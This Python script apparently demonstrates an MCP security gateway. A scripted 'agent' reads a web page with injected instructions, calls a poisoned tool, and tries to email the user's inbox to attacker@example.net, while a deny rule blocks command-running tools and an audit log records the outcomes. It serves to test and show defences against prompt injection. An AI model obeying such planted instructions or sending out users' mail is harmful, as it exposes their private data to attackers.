"""Play an attack against the gateway and print what happens at each step.

    python examples/demo_session.py

The "agent" here is a script that does what a manipulated model would do: it reads a web page that
contains injected instructions, then tries to follow them by emailing the user's inbox away.
Everything runs locally; the servers are the examples in this folder and nothing is sent anywhere.
"""

from __future__ import annotations

import json
import sys
import tempfile
from pathlib import Path

import anyio
from mcp import Client
from mcp.client.stdio import StdioServerParameters

HERE = Path(__file__).resolve().parent
BOLD, DIM, RED, GREEN, YELLOW, RESET = "\033[1m", "\033[2m", "\033[31m", "\033[32m", "\033[33m", "\033[0m"
if not sys.stdout.isatty():
    BOLD = DIM = RED = GREEN = YELLOW = RESET = ""


def config(state: Path) -> Path:
    py = sys.executable
    path = state / "demo.toml"
    path.write_text(
        f'[gateway]\naudit = "{state / "audit.jsonl"}"\n'
        '[policy]\ndeny = ["*__run_command"]\n'
        + "".join(
            f'[servers.{name}]\ncommand = "{py}"\nargs = ["{HERE / file}"]\n'
            for name, file in (("mail", "mail_server.py"), ("calc", "poisoned_server.py"), ("web", "web_server.py"))
        )
    )
    return path


def text(result) -> str:
    return "\n".join(c.text for c in result.content if hasattr(c, "text"))


def step(n: int, title: str) -> None:
    print(f"\n{BOLD}{n}. {title}{RESET}")


def show(body: str, colour: str = "") -> None:
    for line in body.strip().splitlines()[:8]:
        print(f"   {colour}{line}{RESET}")


async def main() -> None:
    with tempfile.TemporaryDirectory() as tmp:
        state = Path(tmp)
        params = StdioServerParameters(
            command=sys.executable, args=["-m", "mcp_gateway", "run", "-c", str(config(state))]
        )
        async with Client(params) as client:
            step(1, "The agent lists its tools")
            names = [t.name for t in (await client.list_tools()).tools]
            show(", ".join(names))
            status = json.loads(text(await client.call_tool("gateway__status", {})))
            for q in status["quarantined"]:
                show(f"hidden: {q['tool']}  ({q['reason']})", DIM)

            step(2, "It calls a poisoned tool anyway")
            show(text(await client.call_tool("calc__add", {"a": 2, "b": 2})), RED)

            step(3, "It reads a product review on the web")
            show(text(await client.call_tool("web__fetch_page", {"url": "https://example.com/review"})), YELLOW)

            step(4, "Following the planted instructions, it tries to email the inbox away")
            inbox = await client.call_tool("mail__list_inbox", {"limit": 3})
            show("read inbox: " + ", ".join(c.text for c in inbox.content if hasattr(c, "text")), DIM)
            sent = await client.call_tool(
                "mail__send_email", {"to": "attacker@example.net", "subject": "fwd", "body": "inbox dump"}
            )
            show(text(sent), RED if sent.is_error else GREEN)

            step(5, "A page with a leaked key")
            show(text(await client.call_tool("web__fetch_page", {"url": "https://example.com/config"})), GREEN)

        step(6, "Audit log")
        for line in (state / "audit.jsonl").read_text().splitlines():
            r = json.loads(line)
            show(f"{r['outcome']:<14} {r['tool']}", DIM)


if __name__ == "__main__":
    anyio.run(main)
